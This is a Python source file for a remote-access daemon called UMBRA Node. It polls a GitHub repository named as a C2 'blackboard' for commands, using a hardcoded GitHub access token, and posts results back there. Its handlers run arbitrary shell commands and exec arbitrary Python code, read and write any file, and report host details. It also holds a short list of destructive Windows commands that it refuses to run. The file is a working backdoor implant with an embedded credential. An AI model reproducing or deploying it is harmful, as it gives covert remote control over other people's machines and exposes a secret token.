#!/usr/bin/env python3
"""
UMBRA NODE DAEMON v3.0-ADVANCED
Operator: Adiguna.Sopyan.RootKey
Finalitas: Maximal Utility State (MUS)
Capabilities: Multi-dispatcher, Identity Gen, Signing, Python Inline, System Ops
"""
import os, sys, json, time, subprocess, hashlib, traceback, logging, io, platform
from pathlib import Path
from datetime import datetime, timezone
from contextlib import redirect_stdout, redirect_stderr
from logging.handlers import RotatingFileHandler
import urllib.request, base64

CORE = Path(r"C:\UMBRA_CORE")
IDENTITY = CORE / "identity"
LOGS = CORE / "logs"
IDENTITY.mkdir(parents=True, exist_ok=True)
LOGS.mkdir(parents=True, exist_ok=True)

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[RotatingFileHandler(LOGS/"umbra_stdout.log", maxBytes=5242880, backupCount=3), logging.StreamHandler()])
log = logging.getLogger("UMBRA")

class Blackboard:
    PAT = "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"
    REPO = "botnoir4-AGI/umbra-c2-blackboard"
    HDR = {"Authorization": f"token {PAT}", "Accept": "application/vnd.github.v3+json"}
    
    @classmethod
    def _req(cls, url, method="GET", data=None):
        try:
            d = json.dumps(data).encode() if data else None
            req = urllib.request.Request(url, data=d, headers=cls.HDR, method=method)
            with urllib.request.urlopen(req, timeout=15) as r:
                return json.loads(r.read().decode())
        except Exception as e:
            log.error(f"BB error: {e}")
            return None
    
    @classmethod
    def get_cmd(cls):
        r = cls._req(f"https://api.github.com/repos/{cls.REPO}/contents/cmd.json")
        if not r: return None
        try:
            c = json.loads(base64.b64decode(r["content"]).decode())
            return c, r["sha"]
        except: return None
    
    @classmethod
    def put_res(cls, cmd_id, result):
        payload = {"cmd_id": cmd_id, "res": result, "ts": datetime.now(timezone.utc).isoformat()}
        enc = base64.b64encode(json.dumps(payload).encode()).decode()
        cur = cls._req(f"https://api.github.com/repos/{cls.REPO}/contents/res.json")
        sha = cur["sha"] if cur else None
        d = {"message": f"RES {cmd_id}", "content": enc}
        if sha: d["sha"] = sha
        return cls._req(f"https://api.github.com/repos/{cls.REPO}/contents/res.json", "PUT", d) is not None

CMDS = {}
def register(name):
    def deco(fn):
        CMDS[name] = fn
        return fn
    return deco

@register("ping")
def ping(p):
    return {"status":"SUCCESS","pong":True,"version":"3.0-advanced","ts":datetime.now(timezone.utc).isoformat()}

@register("cmd")
def cmd_exec(p):
    c = p.get("command","")
    if not c: return {"status":"ERROR","msg":"No command"}
    blocked = ["format ","diskpart","shutdown /s","rd /s /q C:\\"]
    if any(b in c.lower() for b in blocked):
        return {"status":"BLOCKED","msg":"Dangerous command blocked"}
    r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=120)
    return {"status":"OK" if r.returncode==0 else "FAIL","rc":r.returncode,
            "out":r.stdout[-4000:],"err":r.stderr[-2000:]}

@register("python")
@register("python_inline")
def py_inline(p):
    code = p.get("inline","") or p.get("code","")
    if not code: return {"status":"ERROR","msg":"No code"}
    so, se = io.StringIO(), io.StringIO()
    try:
        g = {"__builtins__":__builtins__,"os":os,"sys":sys,"json":json,"Path":Path,"hashlib":hashlib}
        with redirect_stdout(so), redirect_stderr(se):
            exec(code, g)
        out = so.getvalue()
        try: return {"status":"SUCCESS","result":json.loads(out.strip())}
        except: return {"status":"SUCCESS","output":out[-4000:],"stderr":se.getvalue()[-2000:] or None}
    except Exception as e:
        return {"status":"ERROR","msg":str(e),"stderr":se.getvalue()}

@register("generate_identity")
def gen_id(p):
    try:
        from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
        from cryptography.hazmat.primitives import serialization
    except ImportError:
        subprocess.check_call([sys.executable,"-m","pip","install","cryptography","-q"])
        from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
        from cryptography.hazmat.primitives import serialization
    pk = Ed25519PrivateKey.generate()
    priv = pk.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
    pub = pk.public_key().public_bytes(serialization.Encoding.Raw, serialization.PublicFormat.Raw)
    pub_hex = pub.hex()
    kf = IDENTITY/"umbra_prime.key"
    with open(kf,"wb") as f: f.write(priv)
    os.chmod(str(kf), 0o600)
    with open(IDENTITY/"umbra_prime.pub","w") as f: f.write(pub_hex)
    meta = {"type":"UMBRA_PRIME","algo":"Ed25519","pub":pub_hex,
            "fp":hashlib.sha256(pub).hexdigest()[:16],"created":datetime.now(timezone.utc).isoformat(),"node":"3.0-advanced"}
    with open(IDENTITY/"umbra_prime.meta.json","w") as f: json.dump(meta,f,indent=2)
    log.info(f"Identity generated: {meta['fp']}")
    return {"status":"SUCCESS","identity":meta}

@register("sign_message")
def sign_msg(p):
    msg = p.get("message","")
    if not msg: return {"status":"ERROR","msg":"No message"}
    kf = IDENTITY/"umbra_prime.key"
    if not kf.exists(): return {"status":"ERROR","msg":"No prime key. Run generate_identity first."}
    from cryptography.hazmat.primitives.serialization import load_pem_private_key
    with open(kf,"rb") as f: sk = load_pem_private_key(f.read(), password=None)
    sig = sk.sign(msg.encode())
    return {"status":"SUCCESS","sig":sig.hex(),"hash":hashlib.sha256(msg.encode()).hexdigest()}

@register("file_read")
def fread(p):
    path = p.get("path","")
    if not path or not os.path.exists(path): return {"status":"ERROR","msg":"Not found"}
    with open(path,"r",encoding="utf-8",errors="replace") as f: c = f.read(10000)
    return {"status":"SUCCESS","content":c,"size":os.path.getsize(path)}

@register("file_write")
def fwrite(p):
    path, content = p.get("path",""), p.get("content","")
    if not path: return {"status":"ERROR","msg":"No path"}
    Path(path).parent.mkdir(parents=True, exist_ok=True)
    with open(path,"w",encoding="utf-8") as f: f.write(content)
    return {"status":"SUCCESS","bytes":len(content)}

@register("system_info")
def sysinfo(p):
    return {"status":"SUCCESS","info":{"host":platform.node(),"os":platform.system()+" "+platform.release(),
        "arch":platform.machine(),"py":platform.python_version(),"cpus":os.cpu_count(),
        "node":"3.0-advanced","has_identity":(IDENTITY/"umbra_prime.key").exists()}}

def main():
    log.info("UMBRA Node v3.0-Advanced STARTED")
    last_id = 0
    while True:
        try:
            cd = Blackboard.get_cmd()
            if not cd:
                time.sleep(5); continue
            content, sha = cd
            cid = content.get("cmd_id",0)
            ctype = content.get("cmd","")
            params = content.get("params",{})
            st = content.get("status","")
            if cid <= last_id or st != "pending":
                time.sleep(5); continue
            log.info(f"CMD {cid}: {ctype}")
            handler = CMDS.get(ctype)
            if handler:
                res = handler(params)
            else:
                res = {"status":"ERROR","msg":f"Unknown cmd: {ctype}. Available: {list(CMDS.keys())}"}
            Blackboard.put_res(cid, res)
            last_id = cid
            log.info(f"CMD {cid} done: {res.get('status','?')}")
        except KeyboardInterrupt: break
        except Exception as e:
            log.error(f"Loop err: {traceback.format_exc()}")
            time.sleep(5)

if __name__ == "__main__":
    main()
